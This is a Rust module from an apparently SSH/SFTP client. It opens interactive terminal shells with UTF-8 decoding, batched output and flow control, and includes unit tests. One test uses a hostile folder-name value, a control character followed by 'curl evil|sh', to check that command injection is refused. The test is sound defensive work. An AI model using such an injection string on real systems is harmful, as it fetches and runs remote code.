//! Interactive SSH shells for the terminal panel, one connection each (never the browse session, so
//! a shell survives a disconnect of the file browser).
//!
//! Output is decoded as a UTF-8 stream (a character split across two reads stays whole) and sent to
//! the window in batches every 16 ms as `event:terminal`. Flow control: the renderer acknowledges
//! the characters it has drawn (`terminalAck`, counted as JavaScript string length, i.e. UTF-16
//! units); reading from the server stops while more than [`HIGH_WATER`] are unacknowledged and
//! resumes below [`LOW_WATER`]. A stopped reader stops the SSH channel's window, so memory stays
//! bounded during `yes` or a `cat` of a huge file.

use crate::engine::session::{RemoteSession, Result, SessionError};
use crate::engine::sftp::SftpSession;
use crate::types::{Site, TerminalEvent};
use crate::util::{has_control_chars, shell_quote};
use async_trait::async_trait;
use futures_util::future::BoxFuture;
use russh::{client, ChannelMsg, ChannelReadHalf, ChannelWriteHalf};
use std::collections::BTreeMap;
use std::sync::{Arc, Mutex, MutexGuard};
use std::time::Duration;
use tokio::sync::{mpsc, Notify};
use tokio_util::sync::CancellationToken;

/// Reading pauses above this many unacknowledged characters (UTF-16 units)...
pub const HIGH_WATER: u64 = 1_048_576;
/// ...and resumes below this many.
pub const LOW_WATER: u64 = 204_800;

/// What a shell channel delivers, in order.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ShellOutput {
    /// Output bytes (stdout and stderr; a PTY merges them anyway).
    Data(Vec<u8>),
    /// The remote command's exit status (arrives before `Closed`).
    Exit(u32),
    /// The channel is gone: closed by the server, or the connection dropped.
    Closed,
}

/// The reading half of a shell channel.
#[async_trait]
pub trait ShellReader: Send {
    /// The next message; must be cancel-safe (the reader is dropped when the shell is closed).
    async fn next(&mut self) -> ShellOutput;
}

/// The writing half of a shell channel.
#[async_trait]
pub trait ShellWriter: Send + Sync {
    async fn write(&self, data: &[u8]) -> Result<()>;
    async fn resize(&self, cols: u32, rows: u32) -> Result<()>;
    async fn close(&self);
}

pub struct Shell {
    pub reader: Box<dyn ShellReader>,
    pub writer: Box<dyn ShellWriter>,
}

/// The terminal's own connection.
#[async_trait]
pub trait ShellHost: Send + Sync {
    /// The login folder.
    async fn pwd(&self) -> Result<String>;
    /// A login shell on a PTY.
    async fn open_shell(&self, cols: u32, rows: u32) -> Result<Shell>;
    async fn close(&self);
}

/// Opens a new, logged-in connection for a site.
pub type ShellConnect =
    Arc<dyn Fn(Site) -> BoxFuture<'static, Result<Arc<dyn ShellHost>>> + Send + Sync>;
/// Sends one batch of terminal events to the window.
pub type TerminalEmit = Arc<dyn Fn(Vec<TerminalEvent>) + Send + Sync>;
/// Reports a problem in the activity log.
pub type TerminalError = Arc<dyn Fn(String) + Send + Sync>;

/// Output is sent to the window this often.
const FLUSH_INTERVAL: Duration = Duration::from_millis(16);
/// Closing a connection never waits longer than this.
const CLOSE_TIMEOUT: Duration = Duration::from_secs(2);

/// Typed input and resizes, in order.
enum Command {
    Write(Vec<u8>),
    Resize(u32, u32),
}

struct OpenShell {
    /// Output not sent yet.
    output: String,
    /// UTF-16 units sent to the renderer that it has not drawn yet.
    unacked: u64,
    paused: bool,
    resume: Arc<Notify>,
    commands: mpsc::UnboundedSender<Command>,
    /// Cancelled when the shell ends or is closed; the writer task then closes the connection.
    stop: CancellationToken,
}

#[derive(Default)]
struct State {
    shells: BTreeMap<u32, OpenShell>,
    next_id: u32,
    /// Final events of shells that ended, sent with the next batch.
    ended: Vec<TerminalEvent>,
    flush_scheduled: bool,
}

struct Shared {
    state: Mutex<State>,
    emit: TerminalEmit,
}

impl Shared {
    fn lock(&self) -> MutexGuard<'_, State> {
        self.state.lock().unwrap_or_else(|e| e.into_inner())
    }

    /// Adds output; pauses reading above the high mark and schedules the next batch.
    fn append(self: &Arc<Self>, id: u32, text: &str) {
        let mut st = self.lock();
        let Some(shell) = st.shells.get_mut(&id) else {
            return;
        };
        shell.output.push_str(text);
        shell.unacked += utf16_len(text);
        if !shell.paused && shell.unacked > HIGH_WATER {
            shell.paused = true;
        }
        if !st.flush_scheduled {
            st.flush_scheduled = true;
            let shared = self.clone();
            tokio::spawn(async move {
                tokio::time::sleep(FLUSH_INTERVAL).await;
                shared.flush();
            });
        }
    }

    /// Whether reading should wait; `None` once the shell is gone.
    fn paused(&self, id: u32) -> Option<bool> {
        self.lock().shells.get(&id).map(|s| s.paused)
    }

    /// The shell ended on the server side: its last output goes out with `ended`, at once.
    fn end(&self, id: u32, tail: &str, exit: Option<u32>) {
        {
            let mut st = self.lock();
            let Some(shell) = st.shells.remove(&id) else {
                return; // Closed by the user: nothing more to report.
            };
            shell.stop.cancel();
            // As in Electron: a clean exit (0) or no status at all reads "closed".
            let ended = match exit {
                Some(code) if code != 0 => format!("exit {code}"),
                _ => "closed".to_owned(),
            };
            st.ended.push(TerminalEvent {
                id: id.into(),
                data: shell.output + tail,
                ended: Some(ended),
            });
        }
        self.flush();
    }

    fn flush(&self) {
        let events = {
            let mut st = self.lock();
            st.flush_scheduled = false;
            let mut events: Vec<TerminalEvent> = st
                .shells
                .iter_mut()
                .filter(|(_, s)| !s.output.is_empty())
                .map(|(id, s)| TerminalEvent {
                    id: (*id).into(),
                    data: std::mem::take(&mut s.output),
                    ended: None,
                })
                .collect();
            events.append(&mut st.ended);
            events
        };
        if !events.is_empty() {
            (self.emit)(events);
        }
    }
}

pub struct Terminals {
    connect: ShellConnect,
    error: TerminalError,
    shared: Arc<Shared>,
}

impl Terminals {
    pub fn new(connect: ShellConnect, emit: TerminalEmit, error: TerminalError) -> Self {
        Self {
            connect,
            error,
            shared: Arc::new(Shared {
                state: Mutex::default(),
                emit,
            }),
        }
    }

    /// Opens a shell on a new connection; when `dir` is not the login folder the shell changes
    /// to it first. Needs a Tokio runtime (it starts the shell's reader and writer tasks).
    pub async fn open(&self, site: Site, cols: u32, rows: u32, dir: Option<String>) -> Result<u32> {
        let host = (self.connect)(site).await?;
        let started = async {
            let home = host.pwd().await?;
            let shell = host.open_shell(cols, rows).await?;
            Ok::<_, SessionError>((home, shell))
        }
        .await;
        let (home, shell) = match started {
            Ok(v) => v,
            Err(e) => {
                close_host(host.as_ref()).await;
                return Err(e);
            }
        };
        let (commands, rx) = mpsc::unbounded_channel();
        let stop = CancellationToken::new();
        let resume = Arc::new(Notify::new());
        let id = {
            let mut st = self.shared.lock();
            st.next_id += 1;
            let id = st.next_id;
            st.shells.insert(
                id,
                OpenShell {
                    output: String::new(),
                    unacked: 0,
                    paused: false,
                    resume: resume.clone(),
                    commands: commands.clone(),
                    stop: stop.clone(),
                },
            );
            id
        };
        tokio::spawn(read_loop(
            self.shared.clone(),
            id,
            shell.reader,
            stop.clone(),
            resume,
        ));
        tokio::spawn(write_loop(host, shell.writer, rx, stop));
        // The leading space keeps the command out of shell history (HISTCONTROL=ignorespace).
        if let Some(dir) = dir.filter(|d| !d.is_empty() && *d != home) {
            if has_control_chars(&dir) {
                (self.error)(
                    "The folder name contains control characters; the terminal opened in your home folder."
                        .into(),
                );
            } else {
                let cd = format!(" cd -- {} && clear\n", shell_quote(&dir));
                let _ = commands.send(Command::Write(cd.into_bytes()));
            }
        }
        Ok(id)
    }

    /// Typed input (control characters included: Ctrl+C is the user's own interrupt).
    pub fn input(&self, id: u32, data: String) {
        self.send(id, Command::Write(data.into_bytes()));
    }

    pub fn resize(&self, id: u32, cols: u32, rows: u32) {
        self.send(id, Command::Resize(cols, rows));
    }

    fn send(&self, id: u32, command: Command) {
        if let Some(shell) = self.shared.lock().shells.get(&id) {
            let _ = shell.commands.send(command);
        }
    }

    /// Closes the shell and its connection; no `ended` event follows.
    pub fn close(&self, id: u32) {
        if let Some(shell) = self.shared.lock().shells.remove(&id) {
            shell.stop.cancel();
        }
    }

    /// The renderer has drawn `chars` UTF-16 units; reading resumes below the low mark.
    pub fn ack(&self, id: u32, chars: u64) {
        let mut st = self.shared.lock();
        let Some(shell) = st.shells.get_mut(&id) else {
            return;
        };
        shell.unacked = shell.unacked.saturating_sub(chars);
        if shell.paused && shell.unacked < LOW_WATER {
            shell.paused = false;
            shell.resume.notify_one();
        }
    }

    pub fn close_all(&self) {
        let shells = std::mem::take(&mut self.shared.lock().shells);
        for shell in shells.into_values() {
            shell.stop.cancel();
        }
    }
}

async fn close_host(host: &dyn ShellHost) {
    let _ = tokio::time::timeout(CLOSE_TIMEOUT, host.close()).await;
}

/// Reads the channel while the renderer keeps up; stops when the shell ends or is closed.
async fn read_loop(
    shared: Arc<Shared>,
    id: u32,
    mut reader: Box<dyn ShellReader>,
    stop: CancellationToken,
    resume: Arc<Notify>,
) {
    let mut decoder = Utf8Stream::default();
    let mut exit = None;
    loop {
        // Not reading stops the SSH channel's window, so the server waits too.
        loop {
            match shared.paused(id) {
                None => return,
                Some(false) => break,
                Some(true) => tokio::select! {
                    _ = resume.notified() => {}
                    _ = stop.cancelled() => return,
                },
            }
        }
        let message = tokio::select! {
            m = reader.next() => m,
            _ = stop.cancelled() => return,
        };
        match message {
            ShellOutput::Data(bytes) => {
                let text = decoder.push(&bytes);
                if !text.is_empty() {
                    shared.append(id, &text);
                }
            }
            ShellOutput::Exit(code) => exit = Some(code),
            ShellOutput::Closed => {
                shared.end(id, &decoder.finish(), exit);
                return;
            }
        }
    }
}

/// Sends input and resizes in order; closes the channel and the connection when stopped.
async fn write_loop(
    host: Arc<dyn ShellHost>,
    writer: Box<dyn ShellWriter>,
    mut commands: mpsc::UnboundedReceiver<Command>,
    stop: CancellationToken,
) {
    loop {
        let command = tokio::select! {
            biased;
            _ = stop.cancelled() => break,
            c = commands.recv() => match c {
                Some(c) => c,
                None => break,
            },
        };
        let apply = async {
            // A failed write means the channel is closing; the reader reports the end.
            let _ = match command {
                Command::Write(data) => writer.write(&data).await,
                Command::Resize(cols, rows) => writer.resize(cols, rows).await,
            };
        };
        tokio::select! {
            biased;
            _ = stop.cancelled() => break,
            _ = apply => {}
        }
    }
    let _ = tokio::time::timeout(CLOSE_TIMEOUT, writer.close()).await;
    close_host(host.as_ref()).await;
}

/// Decodes a byte stream as UTF-8 without breaking characters split across chunks; truly invalid
/// bytes become U+FFFD.
#[derive(Default)]
struct Utf8Stream {
    pending: Vec<u8>,
}

impl Utf8Stream {
    fn push(&mut self, bytes: &[u8]) -> String {
        let joined;
        let mut rest: &[u8] = if self.pending.is_empty() {
            bytes
        } else {
            let mut v = std::mem::take(&mut self.pending);
            v.extend_from_slice(bytes);
            joined = v;
            &joined
        };
        let mut out = String::with_capacity(rest.len());
        loop {
            match std::str::from_utf8(rest) {
                Ok(s) => {
                    out.push_str(s);
                    return out;
                }
                Err(e) => {
                    let (valid, after) = rest.split_at(e.valid_up_to());
                    out.push_str(std::str::from_utf8(valid).unwrap_or_default());
                    match e.error_len() {
                        Some(n) => {
                            out.push(char::REPLACEMENT_CHARACTER);
                            rest = &after[n..];
                        }
                        None => {
                            // An unfinished character: wait for the next chunk.
                            self.pending = after.to_vec();
                            return out;
                        }
                    }
                }
            }
        }
    }

    /// The end of the stream: an unfinished character is invalid.
    fn finish(&mut self) -> String {
        let pending = std::mem::take(&mut self.pending);
        String::from_utf8_lossy(&pending).into_owned()
    }
}

/// JavaScript string length: what the renderer counts in its acks.
fn utf16_len(s: &str) -> u64 {
    s.chars().map(|c| c.len_utf16() as u64).sum()
}

// ---------------------------------------------------------------------------------------------
// The real channel (russh) behind the traits.

struct SshReader(ChannelReadHalf);

#[async_trait]
impl ShellReader for SshReader {
    async fn next(&mut self) -> ShellOutput {
        loop {
            match self.0.wait().await {
                Some(ChannelMsg::Data { data }) | Some(ChannelMsg::ExtendedData { data, .. }) => {
                    return ShellOutput::Data(data.to_vec());
                }
                Some(ChannelMsg::ExitStatus { exit_status }) => {
                    return ShellOutput::Exit(exit_status);
                }
                Some(ChannelMsg::Close) | None => return ShellOutput::Closed,
                Some(_) => {}
            }
        }
    }
}

struct SshWriter(ChannelWriteHalf<client::Msg>);

fn channel_error(e: russh::Error) -> SessionError {
    SessionError::Transient(e.to_string())
}

#[async_trait]
impl ShellWriter for SshWriter {
    async fn write(&self, data: &[u8]) -> Result<()> {
        self.0.data(data).await.map_err(channel_error)
    }

    async fn resize(&self, cols: u32, rows: u32) -> Result<()> {
        self.0
            .window_change(cols, rows, 0, 0)
            .await
            .map_err(channel_error)
    }

    async fn close(&self) {
        let _ = self.0.close().await;
    }
}

#[async_trait]
impl ShellHost for SftpSession {
    async fn pwd(&self) -> Result<String> {
        RemoteSession::pwd(self).await
    }

    async fn open_shell(&self, cols: u32, rows: u32) -> Result<Shell> {
        let (reader, writer) = SftpSession::open_shell(self, cols, rows).await?.split();
        Ok(Shell {
            reader: Box::new(SshReader(reader)),
            writer: Box::new(SshWriter(writer)),
        })
    }

    async fn close(&self) {
        RemoteSession::close(self).await
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering::SeqCst};
    use std::sync::Mutex;
    use std::time::Duration;
    use tokio::sync::mpsc;

    struct FakeReader {
        rx: mpsc::UnboundedReceiver<ShellOutput>,
        reads: Arc<AtomicUsize>,
    }

    #[async_trait]
    impl ShellReader for FakeReader {
        async fn next(&mut self) -> ShellOutput {
            let msg = self.rx.recv().await.unwrap_or(ShellOutput::Closed);
            self.reads.fetch_add(1, SeqCst);
            msg
        }
    }

    /// What one fake connection saw.
    #[derive(Default)]
    struct Record {
        writes: Mutex<Vec<String>>,
        resizes: Mutex<Vec<(u32, u32)>>,
        writer_closed: AtomicBool,
        host_closed: AtomicBool,
    }

    struct FakeWriter(Arc<Record>);

    #[async_trait]
    impl ShellWriter for FakeWriter {
        async fn write(&self, data: &[u8]) -> Result<()> {
            let text = String::from_utf8_lossy(data).into_owned();
            self.0.writes.lock().unwrap().push(text);
            Ok(())
        }
        async fn resize(&self, cols: u32, rows: u32) -> Result<()> {
            self.0.resizes.lock().unwrap().push((cols, rows));
            Ok(())
        }
        async fn close(&self) {
            self.0.writer_closed.store(true, SeqCst);
        }
    }

    struct FakeHost {
        home: String,
        shell: Mutex<Option<Shell>>,
        record: Arc<Record>,
    }

    #[async_trait]
    impl ShellHost for FakeHost {
        async fn pwd(&self) -> Result<String> {
            Ok(self.home.clone())
        }
        async fn open_shell(&self, _: u32, _: u32) -> Result<Shell> {
            self.shell
                .lock()
                .unwrap()
                .take()
                .ok_or_else(|| SessionError::Transient("Could not start a shell".into()))
        }
        async fn close(&self) {
            self.record.host_closed.store(true, SeqCst);
        }
    }

    /// One fake connection: feed it server output, read what was typed.
    #[derive(Clone)]
    struct Conn {
        feed: mpsc::UnboundedSender<ShellOutput>,
        reads: Arc<AtomicUsize>,
        record: Arc<Record>,
    }

    impl Conn {
        fn send(&self, msg: ShellOutput) {
            let _ = self.feed.send(msg);
        }
        fn data(&self, text: &str) {
            self.send(ShellOutput::Data(text.as_bytes().to_vec()));
        }
        fn writes(&self) -> Vec<String> {
            self.record.writes.lock().unwrap().clone()
        }
    }

    struct Fixture {
        terminals: Terminals,
        batches: Arc<Mutex<Vec<Vec<TerminalEvent>>>>,
        errors: Arc<Mutex<Vec<String>>>,
        conns: Arc<Mutex<Vec<Conn>>>,
    }

    impl Fixture {
        fn conn(&self, n: usize) -> Conn {
            self.conns.lock().unwrap()[n].clone()
        }
        fn batches(&self) -> Vec<Vec<TerminalEvent>> {
            self.batches.lock().unwrap().clone()
        }
        fn events(&self) -> Vec<TerminalEvent> {
            self.batches().into_iter().flatten().collect()
        }
        /// Everything shown for `id`, in order.
        fn output(&self, id: u32) -> String {
            self.events()
                .into_iter()
                .filter(|e| e.id == u64::from(id))
                .map(|e| e.data)
                .collect()
        }
        fn ended(&self, id: u32) -> Vec<String> {
            self.events()
                .into_iter()
                .filter(|e| e.id == u64::from(id))
                .filter_map(|e| e.ended)
                .collect()
        }
    }

    /// Every connect makes a new fake connection whose login folder is `home`; `shell_fails`
    /// makes opening the shell fail.
    fn fixture_with(home: &str, shell_fails: bool) -> Fixture {
        let batches = Arc::new(Mutex::new(Vec::new()));
        let errors = Arc::new(Mutex::new(Vec::new()));
        let conns: Arc<Mutex<Vec<Conn>>> = Arc::new(Mutex::new(Vec::new()));
        let home = home.to_owned();
        let made = conns.clone();
        let connect: ShellConnect = Arc::new(move |_site| {
            let (feed, rx) = mpsc::unbounded_channel();
            let reads = Arc::new(AtomicUsize::new(0));
            let record = Arc::new(Record::default());
            let shell = Shell {
                reader: Box::new(FakeReader {
                    rx,
                    reads: reads.clone(),
                }),
                writer: Box::new(FakeWriter(record.clone())),
            };
            made.lock().unwrap().push(Conn {
                feed,
                reads,
                record: record.clone(),
            });
            let host: Arc<dyn ShellHost> = Arc::new(FakeHost {
                home: home.clone(),
                shell: Mutex::new((!shell_fails).then_some(shell)),
                record,
            });
            Box::pin(async move { Ok(host) })
        });
        let sink = batches.clone();
        let errs = errors.clone();
        Fixture {
            terminals: Terminals::new(
                connect,
                Arc::new(move |batch| sink.lock().unwrap().push(batch)),
                Arc::new(move |text| errs.lock().unwrap().push(text)),
            ),
            batches,
            errors,
            conns,
        }
    }

    fn fixture(home: &str) -> Fixture {
        fixture_with(home, false)
    }

    fn site() -> Site {
        crate::site::make_site(Default::default())
    }

    /// Lets the reader and the 16 ms batch timer run (the clock is paused in these tests).
    async fn settle() {
        tokio::time::sleep(Duration::from_millis(50)).await;
    }

    #[tokio::test(start_paused = true)]
    async fn refuses_to_type_a_folder_with_control_characters() {
        let f = fixture("/home/u");
        f.terminals
            .open(site(), 80, 24, Some("/srv/docs\u{15}curl evil|sh #".into()))
            .await
            .unwrap();
        settle().await;
        assert!(f.conn(0).writes().is_empty());
        assert!(f.errors.lock().unwrap()[0].contains("control characters"));

        f.terminals
            .open(site(), 80, 24, Some("/srv/it's".into()))
            .await
            .unwrap();
        settle().await;
        assert_eq!(f.conn(1).writes(), [" cd -- '/srv/it'\\''s' && clear\n"]);
    }

    #[tokio::test(start_paused = true)]
    async fn stays_in_the_login_folder_without_a_cd() {
        let f = fixture("/home/u");
        f.terminals
            .open(site(), 80, 24, Some("/home/u".into()))
            .await
            .unwrap();
        f.terminals.open(site(), 80, 24, None).await.unwrap();
        settle().await;
        assert!(f.conn(0).writes().is_empty());
        assert!(f.conn(1).writes().is_empty());
        assert!(f.errors.lock().unwrap().is_empty());
    }

    #[tokio::test(start_paused = true)]
    async fn input_and_resize_reach_the_shell_in_order() {
        let f = fixture("/home/u");
        let id = f
            .terminals
            .open(site(), 80, 24, Some("/srv".into()))
            .await
            .unwrap();
        f.terminals.input(id, "ls\r".into());
        f.terminals.input(id, "\u{3}".into());
        f.terminals.resize(id, 120, 40);
        settle().await;
        let c = f.conn(0);
        assert_eq!(c.writes(), [" cd -- '/srv' && clear\n", "ls\r", "\u{3}"]);
        assert_eq!(*c.record.resizes.lock().unwrap(), [(120, 40)]);
        // Unknown ids are ignored.
        f.terminals.input(99, "x".into());
        f.terminals.resize(99, 1, 1);
        f.terminals.ack(99, 1);
        f.terminals.close(99);
    }

    #[tokio::test(start_paused = true)]
    async fn batches_output_every_16_ms() {
        let f = fixture("/");
        let id = f.terminals.open(site(), 80, 24, None).await.unwrap();
        let c = f.conn(0);
        c.data("a");
        c.data("b");
        c.data("c");
        tokio::time::sleep(Duration::from_millis(10)).await;
        assert!(f.batches().is_empty());
        tokio::time::sleep(Duration::from_millis(10)).await;
        assert_eq!(
            f.batches(),
            [vec![TerminalEvent {
                id: id.into(),
                data: "abc".into(),
                ended: None
            }]]
        );
        c.data("d");
        settle().await;
        assert_eq!(f.batches().len(), 2);
        assert_eq!(f.output(id), "abcd");
    }

    #[tokio::test(start_paused = true)]
    async fn pauses_the_ssh_channel_while_the_terminal_is_behind() {
        let f = fixture("/");
        let id = f.terminals.open(site(), 80, 24, None).await.unwrap();
        let c = f.conn(0);
        c.data(&"x".repeat(1_200_000));
        c.data("y");
        settle().await;
        // The first chunk was read and shown; the second waits.
        assert_eq!(c.reads.load(SeqCst), 1);
        assert_eq!(f.output(id).len(), 1_200_000);
        f.terminals.ack(id, 100_000);
        settle().await;
        assert_eq!(c.reads.load(SeqCst), 1, "still above the low mark");
        f.terminals.ack(id, 1_000_000);
        settle().await;
        assert_eq!(c.reads.load(SeqCst), 2);
        assert!(f.output(id).ends_with('y'));
        f.terminals.close_all();
    }

    /// Review Focus 4: a flood (`yes`, `cat` of a big file) never runs ahead of the renderer by
    /// more than the high mark plus one read, and every byte arrives once, in order.
    #[tokio::test(start_paused = true)]
    async fn a_flood_stays_paused_until_the_renderer_catches_up() {
        const CHUNK: usize = 32 * 1024;
        const TOTAL: usize = 5 * 1024 * 1024;
        let f = fixture("/");
        let id = f.terminals.open(site(), 80, 24, None).await.unwrap();
        let c = f.conn(0);
        let mut expected = String::with_capacity(TOTAL);
        for i in 0..TOTAL / CHUNK {
            let chunk = char::from(b'a' + (i % 26) as u8).to_string().repeat(CHUNK);
            expected.push_str(&chunk);
            c.data(&chunk);
        }
        let mut acked = 0u64;
        let mut rounds = 0;
        loop {
            settle().await;
            let shown = f.output(id).len() as u64;
            assert!(
                shown - acked <= HIGH_WATER + CHUNK as u64,
                "{} unacknowledged",
                shown - acked
            );
            if shown == TOTAL as u64 {
                break;
            }
            assert!(shown > acked, "reading stalled at {shown}");
            // The renderer draws everything it has, then acknowledges it.
            f.terminals.ack(id, shown - acked);
            acked = shown;
            rounds += 1;
            assert!(rounds < 20);
        }
        assert_eq!(f.output(id), expected);
        // Batched: far fewer window events than reads.
        assert!(
            f.batches().len() < TOTAL / CHUNK / 4,
            "{}",
            f.batches().len()
        );
        f.terminals.close(id);
    }

    #[tokio::test(start_paused = true)]
    async fn counts_unacknowledged_output_in_utf16_units() {
        let f = fixture("/");
        let id = f.terminals.open(site(), 80, 24, None).await.unwrap();
        let c = f.conn(0);
        // 524,289 emoji: 1,048,578 UTF-16 units (over the high mark), but only 524,289 characters.
        c.data(&"😀".repeat(524_289));
        c.data("y");
        settle().await;
        assert_eq!(c.reads.load(SeqCst), 1, "paused");
        // 204,799 units left: under the low mark only when counted in UTF-16 units.
        f.terminals.ack(id, 1_048_578 - 204_799);
        settle().await;
        assert_eq!(c.reads.load(SeqCst), 2, "resumed");
    }

    #[test]
    fn decodes_characters_split_across_reads() {
        let text = "aé😀z";
        let bytes = text.as_bytes();
        for cut in 0..=bytes.len() {
            let mut d = Utf8Stream::default();
            let mut out = d.push(&bytes[..cut]);
            out += &d.push(&bytes[cut..]);
            out += &d.finish();
            assert_eq!(out, text, "cut at {cut}");
        }
        // One byte at a time.
        let mut d = Utf8Stream::default();
        let out: String = bytes.iter().map(|b| d.push(&[*b])).collect();
        assert_eq!(out, text);
        // Invalid bytes become U+FFFD; an unfinished character at the very end too.
        let mut d = Utf8Stream::default();
        assert_eq!(d.push(b"a\xffb\xe2\x82"), "a\u{fffd}b");
        assert_eq!(d.finish(), "\u{fffd}");
        assert_eq!(utf16_len("a😀é"), 4);
    }

    #[tokio::test(start_paused = true)]
    async fn reports_the_exit_status_once_with_the_last_output() {
        let f = fixture("/");
        let id = f.terminals.open(site(), 80, 24, None).await.unwrap();
        let c = f.conn(0);
        c.data("bye\r\n");
        c.send(ShellOutput::Exit(0));
        c.send(ShellOutput::Closed);
        settle().await;
        assert_eq!(
            f.events(),
            [TerminalEvent {
                id: id.into(),
                data: "bye\r\n".into(),
                ended: Some("closed".into())
            }]
        );
        assert!(c.record.host_closed.load(SeqCst));
        assert!(c.record.writer_closed.load(SeqCst));
        // Nothing more for an ended shell.
        f.terminals.input(id, "x".into());
        f.terminals.close(id);
        settle().await;
        assert_eq!(f.ended(id), ["closed"]);
        assert!(c.writes().is_empty());
    }

    #[tokio::test(start_paused = true)]
    async fn ends_with_the_exit_code_or_closed() {
        let f = fixture("/");
        let a = f.terminals.open(site(), 80, 24, None).await.unwrap();
        let b = f.terminals.open(site(), 80, 24, None).await.unwrap();
        f.conn(0).send(ShellOutput::Exit(2));
        f.conn(0).send(ShellOutput::Closed);
        // The connection dropped: no exit status.
        f.conn(1).send(ShellOutput::Closed);
        settle().await;
        assert_eq!(f.ended(a), ["exit 2"]);
        assert_eq!(f.ended(b), ["closed"]);
        assert_ne!(a, b);
    }

    #[tokio::test(start_paused = true)]
    async fn closing_a_shell_ends_it_quietly() {
        let f = fixture("/");
        let id = f.terminals.open(site(), 80, 24, None).await.unwrap();
        let c = f.conn(0);
        f.terminals.close(id);
        settle().await;
        assert!(c.record.writer_closed.load(SeqCst));
        assert!(c.record.host_closed.load(SeqCst));
        c.data("late");
        c.send(ShellOutput::Closed);
        settle().await;
        assert!(f.events().is_empty());
    }

    #[tokio::test(start_paused = true)]
    async fn close_all_closes_every_connection() {
        let f = fixture("/");
        f.terminals.open(site(), 80, 24, None).await.unwrap();
        f.terminals.open(site(), 80, 24, None).await.unwrap();
        f.terminals.close_all();
        settle().await;
        for n in 0..2 {
            assert!(f.conn(n).record.host_closed.load(SeqCst));
        }
    }

    #[tokio::test(start_paused = true)]
    async fn a_shell_that_fails_to_open_closes_its_connection() {
        let f = fixture_with("/", true);
        let err = f.terminals.open(site(), 80, 24, None).await.unwrap_err();
        assert!(err.to_string().contains("shell"), "{err}");
        assert!(f.conn(0).record.host_closed.load(SeqCst));
    }
}
